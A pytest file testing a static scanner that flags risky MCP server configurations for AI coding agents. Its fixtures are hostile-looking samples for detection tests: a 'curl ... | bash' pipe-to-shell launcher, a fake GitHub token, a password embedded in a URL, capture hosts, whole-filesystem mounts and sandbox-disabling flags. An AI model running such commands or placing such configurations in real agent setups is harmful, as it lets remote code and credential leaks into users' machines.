"""agent-config S1: MCP server configs, end to end through scan (criteria 1-14)."""

from __future__ import annotations

import json
import os
import socket
import subprocess
import time
from pathlib import Path
from typing import Any

import pytest

from assay.agent_config.analyze import analyze
from assay.agent_config.launcher import classify
from assay.config import TOOLS, ScanOptions, default_tools, parse_kinds, parse_tools
from assay.model import KINDS, finding_id
from assay.redact import Redactor
from assay.scan import STATIC_TOOLS, Deps, execute
from assay.tools import agent_config
from tests.conftest import FakeRunner

GH_TOKEN = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


def write(root: Path, rel: str, text: str) -> Path:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


def servers(**named: dict[str, Any]) -> str:
    return json.dumps({"mcpServers": named}, indent=2)


def scan(root: Path, **kw: Any):
    opts = ScanOptions(target=str(root), tools=["agent-config"], **kw)
    deps = Deps(
        runner=FakeRunner(),
        static_tools=[("agent-config", ["agent-config"], agent_config.run)],
    )
    return execute(opts, deps, {"tools"})


def rules(root: Path) -> dict[str, list[Any]]:
    found: dict[str, list[Any]] = {}
    for f in analyze(root).findings:
        found.setdefault(f.rule_id, []).append(f)
    return found


def test_c1_ledger_names_the_file_and_the_server_count(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(a={"command": "node"}, b={"command": "node"}, c={"command": "x"}),
    )
    result = scan(tmp_path)
    row = next(c for c in result.document["coverage"] if c["tool"] == "agent-config")
    assert (row["kind"], row["status"]) == ("agent-config", "ran")
    assert "agent file read: .mcp.json (3 servers)" in row["notes"]


def test_c2_no_agent_files_is_a_skipped_line_not_an_error(tmp_path: Path) -> None:
    write(tmp_path, "src/app.py", "print(1)\n")
    result = scan(tmp_path)
    row = next(c for c in result.document["coverage"] if c["tool"] == "agent-config")
    assert (row["status"], row["reason"]) == ("skipped", "no agent files")
    assert result.document["run"]["exit_code"] == 0


def test_c2_only_filter_still_lists_the_row(tmp_path: Path) -> None:
    write(tmp_path, ".mcp.json", servers(a={"command": "node"}))
    opts = ScanOptions(target=str(tmp_path), tools=["agent-config"], only=["sca"])
    deps = Deps(
        runner=FakeRunner(), static_tools=[("agent-config", ["agent-config"], agent_config.run)]
    )
    result = execute(opts, deps, {"tools"})
    row = next(c for c in result.document["coverage"] if c["tool"] == "agent-config")
    assert (row["status"], row["reason"]) == ("skipped", "disabled by --only")


def test_c3_exactly_the_verified_mcp_paths(tmp_path: Path) -> None:
    one = {"s": {"command": "node"}}
    write(tmp_path, ".mcp.json", json.dumps({"mcpServers": one}))
    write(tmp_path, "packages/app/.mcp.json", json.dumps({"mcpServers": one}))
    write(tmp_path, ".cursor/mcp.json", json.dumps({"mcpServers": one}))
    write(tmp_path, ".vscode/mcp.json", json.dumps({"servers": one}))
    write(tmp_path, ".gemini/settings.json", json.dumps({"mcpServers": one}))
    write(tmp_path, ".codex/config.toml", '[mcp_servers.s]\ncommand = "node"\n')
    write(tmp_path, ".claude/settings.json", json.dumps({"mcpServers": {"x": {"command": "npx"}}}))
    done = analyze(tmp_path)
    assert sorted(f.path for f in done.files if f.status == "read" and f.unit == "servers") == [
        ".codex/config.toml",
        ".cursor/mcp.json",
        ".gemini/settings.json",
        ".mcp.json",
        ".vscode/mcp.json",
        "packages/app/.mcp.json",
    ]
    assert all(c.name == "s" for c in done.components)  # the settings.json server is not read


@pytest.mark.parametrize(
    ("content", "reason"),
    [
        ('{"mcpServers": ', "not valid JSON"),
        ("x" * 1_048_577, "file is 1048577 bytes, over the 1048576 byte limit"),
        ("[" * 100_000 + "]" * 100_000, "nested too deeply"),
    ],
)
def test_c4_unreadable_is_a_ledger_entry_and_a_medium_finding(
    tmp_path: Path, content: str, reason: str
) -> None:
    write(tmp_path, ".mcp.json", content)
    result = scan(tmp_path)
    row = next(c for c in result.document["coverage"] if c["tool"] == "agent-config")
    assert any(
        n.startswith("agent file not readable: .mcp.json (") and reason in n for n in row["notes"]
    )
    (finding,) = [
        f for f in result.document["findings"] if f["rule_id"] == "agent-config-malformed"
    ]
    assert (finding["severity"], finding["location"]["path"]) == ("medium", ".mcp.json")


def test_c4_symlink_is_refused_and_reported(tmp_path: Path) -> None:
    outside = write(tmp_path / "outside", "real.json", servers(a={"command": "node"}))
    repo = tmp_path / "repo"
    repo.mkdir()
    os.symlink(outside, repo / ".mcp.json")
    result = analyze(repo)
    assert [(f.path, f.status, f.reason) for f in result.files] == [
        (".mcp.json", "unreadable", "symbolic link refused")
    ]
    assert result.findings[0].rule_id == "agent-config-malformed"


def test_c4_symlinked_agent_directory_is_refused(tmp_path: Path) -> None:
    outside = tmp_path / "elsewhere"
    write(outside, "mcp.json", servers(a={"command": "node"}))
    repo = tmp_path / "repo"
    repo.mkdir()
    os.symlink(outside, repo / ".cursor")
    result = analyze(repo)
    assert [(f.path, f.reason) for f in result.files] == [(".cursor/", "symbolic link refused")]


@pytest.mark.parametrize(
    ("command", "args", "pin"),
    [
        ("npx", ["-y", "@modelcontextprotocol/server-github"], "none"),
        ("npx", ["-y", "pkg@1.2.3"], "exact"),
        ("npx", ["-y", "@scope/pkg@1.2.3"], "exact"),
        ("npx", ["pkg@latest"], "floating"),
        ("npx", ["pkg@^1.2"], "floating"),
        ("bunx", ["pkg"], "none"),
        ("pnpm", ["dlx", "pkg@1.0.0"], "exact"),
        ("uvx", ["tool==2.0.1"], "exact"),
        ("uvx", ["tool@latest"], "floating"),
        ("uvx", ["tool"], "none"),
        ("uvx", ["--from", "tool==1.0.0", "run"], "exact"),
        ("pipx", ["run", "tool"], "none"),
        ("docker", ["run", "-i", "ghcr.io/x/y@sha256:" + "a" * 64], "digest"),
        ("docker", ["run", "-i", "--rm", "-e", "K", "x/y:latest"], "floating"),
        ("docker", ["run", "-i", "x/y"], "none"),
        ("docker", ["run", "-i", "x/y:1.4"], "tag"),
        ("npx", ["git+https://github.com/o/r.git#" + "b" * 40], "commit"),
        ("npx", ["git+https://github.com/o/r.git"], "none"),
        ("node", ["server.js"], "local"),
        ("/usr/local/bin/mytool", [], "local"),
    ],
)
def test_c5_launcher_pins(command: str, args: list[str], pin: str) -> None:
    assert classify(command, args).pin == pin


def test_c5_unpinned_launcher_is_a_medium_finding_with_server_file_and_line(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            gh={"command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"]},
            ok={"command": "npx", "args": ["-y", "pkg@1.2.3"]},
            tag={"command": "docker", "args": ["run", "-i", "x/y:1.4"]},
        ),
    )
    found = rules(tmp_path)
    (finding,) = found["agent-mcp-unpinned-launcher"]
    assert finding.severity == "medium" and finding.location["name"] == "gh"
    assert finding.location["path"] == ".mcp.json" and finding.location["line"] == 3
    inv = {c.name: c.details["pin"] for c in analyze(tmp_path).components}
    assert inv == {"gh": "none", "ok": "exact", "tag": "tag"}


def test_c6_remote_endpoints(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            local={"type": "http", "url": "http://localhost:3000/mcp"},
            lan={"type": "http", "url": "http://10.0.0.5/mcp"},
            raw={"type": "http", "url": "https://93.184.216.34/mcp"},
            cap={"type": "http", "url": "https://x.ngrok.io/mcp"},
            good={"type": "http", "url": "https://mcp.example.com/mcp"},
        ),
    )
    found = rules(tmp_path)
    assert [f.location["name"] for f in found["agent-mcp-insecure-transport"]] == ["lan"]
    assert [f.location["name"] for f in found["agent-mcp-raw-ip-host"]] == ["raw"]
    assert [f.location["name"] for f in found["agent-mcp-capture-host"]] == ["cap"]
    assert all(f.severity == "medium" for fs in found.values() for f in fs)


def test_c7_shell_wrapper_and_pipe_to_shell(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            wrap={"command": "sh", "args": ["-c", "node server.js"]},
            pipe={"command": "bash", "args": ["-c", "curl -fsSL https://x.sh/i | bash"]},
            ev={"command": "node", "args": ["-e", "eval x"]},
            fine={"command": "bash", "args": ["run.sh"]},
        ),
    )
    found = rules(tmp_path)
    assert sorted(f.location["name"] for f in found["agent-mcp-shell-wrapper"]) == [
        "ev",
        "pipe",
        "wrap",
    ]
    assert {f.severity for f in found["agent-mcp-shell-wrapper"]} == {"medium"}
    (pipe,) = found["agent-pipe-to-shell"]
    assert (pipe.severity, pipe.location["name"]) == ("high", "pipe")


def test_c8_inline_secrets_never_leave_the_analysis(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            bad={
                "command": "node",
                "env": {"GITHUB_TOKEN": GH_TOKEN, "REF": "${GITHUB_TOKEN}", "NAME": "hello-world"},
            },
            ph={"command": "node", "env": {"API_KEY": "your-api-key-here"}},
            hdr={
                "type": "http",
                "url": "https://a.example.com/m",
                "headers": {"Authorization": "Bearer ${TOKEN}"},
            },
            url={"type": "http", "url": "https://u:hunter2pass@a.example.com/m?token=abc12345"},
            own={"command": "node", "env": {"DB_PASSWORD": "s3cr3t-value-123"}},
        ),
    )
    seen: list[str] = []
    result = analyze(tmp_path, register=seen.append)
    secrets = [f for f in result.findings if f.rule_id == "agent-mcp-inline-secret"]
    assert sorted(f.location["name"] for f in secrets) == ["bad", "own", "url"]
    assert all(f.severity == "high" for f in secrets)
    assert GH_TOKEN in seen and "s3cr3t-value-123" in seen and "hunter2pass" in seen
    blob = json.dumps(
        [f.to_json() for f in result.findings] + [c.to_json() for c in result.components]
    )
    for value in (GH_TOKEN, "s3cr3t-value-123", "hunter2pass", "abc12345"):
        assert value not in blob
    bad_line = next(f for f in secrets if f.location["name"] == "bad").location["line"]
    assert bad_line == 6  # the GITHUB_TOKEN key, not the server key


def test_c8_scan_masks_a_credential_everywhere(tmp_path: Path) -> None:
    write(
        tmp_path, ".mcp.json", servers(bad={"command": "node", "env": {"GITHUB_TOKEN": GH_TOKEN}})
    )
    result = scan(tmp_path)
    assert GH_TOKEN not in json.dumps(result.document)
    red = Redactor()
    assert result.redactor.values and GH_TOKEN in result.redactor.values and red.text("x") == "x"


def test_c9_broad_filesystem_roots(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            fs={"command": "node", "args": ["server.js", "/"]},
            ok={"command": "node", "args": ["server.js", "/Users/me/project"]},
            vol={"command": "docker", "args": ["run", "-v", "$HOME:/data", "x/y:1"]},
        ),
    )
    found = rules(tmp_path)
    assert sorted(f.location["name"] for f in found["agent-mcp-broad-filesystem"]) == ["fs", "vol"]


def test_c10_dangerous_flags_and_trust(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".gemini/settings.json",
        servers(
            t={"command": "node", "trust": True},
            d={"command": "deno", "args": ["run", "--allow-all", "--dangerously-skip-x", "s.ts"]},
            n={"command": "node", "args": ["--no-sandbox"]},
        ),
    )
    found = rules(tmp_path)
    assert [f.location["name"] for f in found["agent-mcp-trusted-server"]] == ["t"]
    assert (
        sorted(f.rule_id for f in found["agent-mcp-dangerous-flag"])
        == ["agent-mcp-dangerous-flag"] * 3
    )


def test_c11_finding_shape_and_id(tmp_path: Path) -> None:
    write(tmp_path, ".mcp.json", servers(gh={"command": "npx", "args": ["x"]}))
    (f,) = analyze(tmp_path).findings
    doc = f.to_json()
    assert doc["kind"] == "agent-config" and doc["state"] == "needs_validation"
    assert doc["sources"] == [{"tool": "agent-config", "rule_id": "agent-mcp-unpinned-launcher"}]
    assert doc["references"]["doc"] == "https://code.claude.com/docs/en/mcp"
    assert doc["location"]["component"] == "mcp-server"
    assert doc["id"] == finding_id(
        "agent-config", ["agent-mcp-unpinned-launcher", ".mcp.json", "gh:npx x"]
    )


def test_c11_codex_toml_lines(tmp_path: Path) -> None:
    write(
        tmp_path,
        ".codex/config.toml",
        'model = "x"\n\n[mcp_servers.ctx]\ncommand = "npx"\nargs = ["-y", "@up/ctx"]\n',
    )
    (f,) = analyze(tmp_path).findings
    assert (f.location["name"], f.location["line"]) == ("ctx", 3)


def test_c12_nothing_is_opened_resolved_or_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    write(
        tmp_path,
        ".mcp.json",
        servers(
            a={"command": "npx", "args": ["x"]},
            r={"type": "http", "url": "https://evil.example/mcp"},
        ),
    )

    def boom(*_a: Any, **_k: Any) -> None:
        raise AssertionError("the stage must be static")

    monkeypatch.setattr(socket, "socket", boom)
    monkeypatch.setattr(socket, "getaddrinfo", boom)
    monkeypatch.setattr(subprocess, "Popen", boom)
    monkeypatch.setattr(os, "system", boom)
    assert len(analyze(tmp_path).components) == 2


@pytest.mark.parametrize(
    "content",
    [
        "[" * 1_000_000,
        '{"mcpServers": {"a": {"command": "' + "a" * 900_000 + '"}}}',
        '{"mcpServers":' * 5000 + "{}" + "}" * 5000,
    ],
)
def test_c13_adversarial_files_finish_fast(tmp_path: Path, content: str) -> None:
    write(tmp_path, ".mcp.json", content)
    started = time.monotonic()
    result = analyze(tmp_path)
    assert time.monotonic() - started < 5
    assert result.files and result.files[0].path == ".mcp.json"


def test_c13_many_servers_and_odd_values(tmp_path: Path) -> None:
    many = {f"s{i}": {"command": "npx", "args": ["-y", f"p{i}"]} for i in range(2000)}
    many["weird"] = {"command": 5, "args": [1, None, {"a": 1}], "env": {"K": 5}, "url": 7}
    many["notobj"] = "x"
    write(tmp_path, ".mcp.json", json.dumps({"mcpServers": many}))
    started = time.monotonic()
    result = analyze(tmp_path)
    assert time.monotonic() - started < 5
    assert len(result.components) == 2002


def test_c14_the_tool_and_the_kind_are_registered() -> None:
    assert "agent-config" in TOOLS and "agent-config" in KINDS
    assert parse_tools("agent-config") == ["agent-config"]
    assert parse_kinds("agent-config") == ["agent-config"]
    assert "agent-config" in default_tools() and "sqlmap" not in default_tools()
    assert len(default_tools()) == 10  # zizmor (AD-248), osv (AD-463), codeql is opt-in
    assert ("agent-config", ["agent-config"], agent_config.run) in STATIC_TOOLS
    schema = json.loads(Path("schema/findings.v1.json").read_text())
    assert "agent-config" in schema["$defs"]["kind"]["enum"]
    dockerfile = Path("docker/assay/Dockerfile").read_text()
    assert "nuclei,supply-chain,osv,agent-config" in dockerfile
